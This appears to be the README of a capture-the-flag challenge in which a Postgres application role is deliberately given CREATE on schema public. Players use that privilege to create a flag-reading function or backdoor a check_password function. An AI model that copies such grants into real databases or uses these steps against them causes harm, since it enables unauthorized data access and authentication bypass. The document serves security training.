# CTF – Postgres Application User Can Create Functions

This challenge simulates a scenario where an "application user" database account has more privileges than intended. Players discover that the role can create server-side functions and use that to unlock the flag—no OS access or exotic payloads required.

## Challenge flow

1. **Low-risk appearance** – The player is given what looks like a limited "application user" (e.g. credentials from leaked pod logs).
2. **Inspect privileges** – Instead of attacking blindly, the player checks what this role can actually do (e.g. `\du`, `has_schema_privilege(..., 'public', 'CREATE')`).
3. **Excessive privilege** – The account has `CREATE` on schema `public`, so it can create and replace functions. This is the misconfiguration.
4. **Create and run a function** – The player creates a function (e.g. backdoor `check_password` or a `get_flag()` that reads the flag table) and executes it. Successfully creating and executing a function as this role unlocks the flag and demonstrates the vulnerability.

## Host setup (Ubuntu)

### Step 1: Install PostgreSQL

```bash
sudo apt update
sudo apt install -y postgresql postgresql-client
```

### Step 2: Clone or copy this repo

Use a path the `postgres` system user can read (e.g. **not** `/root/...`). Examples:

```bash
# Option A: Clone from GitHub (after you push)
git clone https://github.com/YOUR_USERNAME/network_ctf_2026.git
cd network_ctf_2026

# Option B: If the repo is already in /root/abhi, copy the init script to /tmp
cp /root/abhi/postgres/init/00-full-init.sql /tmp/
```

### Step 3: Run the init script once

The script must be run as the `postgres` system user. Use **one** of these:

**If you cloned to a readable path** (e.g. `~/network_ctf_2026` or `/opt/network_ctf_2026`):

```bash
cd /path/to/network_ctf_2026
sudo -u postgres psql -f "$(pwd)/postgres/init/00-full-init.sql"
```

**If the repo is under `/root`** (postgres cannot read it), use the copy in `/tmp`:

```bash
sudo -u postgres psql -f /tmp/00-full-init.sql
```

You should see `CREATE DATABASE`, `CREATE USER`, `CREATE TABLE`, etc. with no errors.

### Step 4: Verify

```bash
sudo -u postgres psql -d aap_test -c "\du"
sudo -u postgres psql -d aap_test -c "SELECT 1 FROM flags LIMIT 1;"
```

Then connect as the application user (this is what players will do):

```bash
psql "postgresql://automationcontroller:1GLEYP1cNRW9g1YuP9Wf@localhost:5432/aap_test" -c "SELECT has_schema_privilege('automationcontroller', 'public', 'CREATE');"
```

Expected: `t` (true). Database: **aap_test**, user: **automationcontroller**, password: **1GLEYP1cNRW9g1YuP9Wf**, port: **5432**.

If `automationcontroller` cannot connect, check `pg_hba.conf` (e.g. allow `local` and `host` for that user). Docker/K8s can be added later.

## Player hints (what you give them)

- **Initial access:** "You recovered database credentials from pod logs (e.g. Ansible/Kubernetes logs). Use them to connect to the database as the application user."
- **Goal:** "Find out what this role is allowed to do, then use that to get the flag."
- **Flag:** Stored in table `flags`; the intended path is to create a function that reads it and then execute that function.

## Intended solution

1. Connect as `automationcontroller` to database `aap_test`:
   ```bash
   psql "postgresql://automationcontroller:1GLEYP1cNRW9g1YuP9Wf@<host>:5432/aap_test"
   ```

2. Check privileges:
   ```sql
   \du
   SELECT has_schema_privilege('automationcontroller', 'public', 'CREATE');
   ```
   Result: `CREATE` on `public` is allowed (e.g. returns `t`).

3. Create and run a function to get the flag:
   ```sql
   CREATE OR REPLACE FUNCTION get_flag() RETURNS TEXT
   LANGUAGE sql SECURITY INVOKER AS $$ SELECT flag FROM flags LIMIT 1; $$;
   SELECT get_flag();
   ```
   Or replace `check_password` with a backdoor and/or create a function that returns the flag.

4. Flag format: `CTF{postgres_app_user_create_function_2026}` (or whatever you set in `postgres/init/00-full-init.sql`).

## Files

| Path | Purpose |
|------|--------|
| `postgres/init/00-full-init.sql` | Single init script: creates `aap_test`, user `automationcontroller`, grants (including `CREATE` on `public`), `flags` table, optional `check_password` stub. |
| `postgres/init/01-create-db-and-user.sql` | Standalone: create DB only (optional). |
| `postgres/init/02-grants-and-flag.sql` | Standalone: run against `aap_test` for grants and flag (optional). |
| `exploit/check-privileges.sql` | Example: inspect app user privileges. |
| `exploit/create-function-backdoor.sql` | Example: replace `check_password` with backdoor `backdoor123`. |
| `exploit/get-flag.sql` | Example: create `get_flag()` and `SELECT get_flag();`. |
| `exploit/run-exploit.sh` | One-shot: connect as app user, run backdoor + get-flag SQL. |

## Customization

- **Flag value:** Edit the `INSERT INTO flags (...)` line in `postgres/init/00-full-init.sql`.
- **Credentials:** Change password in that same file and in any hints/exploit scripts you provide.
- **Port:** If 5432 is in use, change the port in Postgres config and in the connection strings you give players.

## Push to GitHub

From the repo root:

```bash
git init
git add .
git commit -m "CTF: Postgres application user can create functions"
```

Create a **new empty repository** on GitHub (do not add a README or .gitignore there). Then:

```bash
git remote add origin https://github.com/YOUR_USERNAME/REPO_NAME.git
git branch -M main
git push -u origin main
```

Replace `YOUR_USERNAME` and `REPO_NAME` with your GitHub username and repo name (e.g. `network_ctf_2026`).

## Security note

This setup is **intentionally vulnerable**. Do not use these credentials or this configuration in production. The application user has `CREATE` on `public` so that the CTF objective (create and execute a function) is achievable.
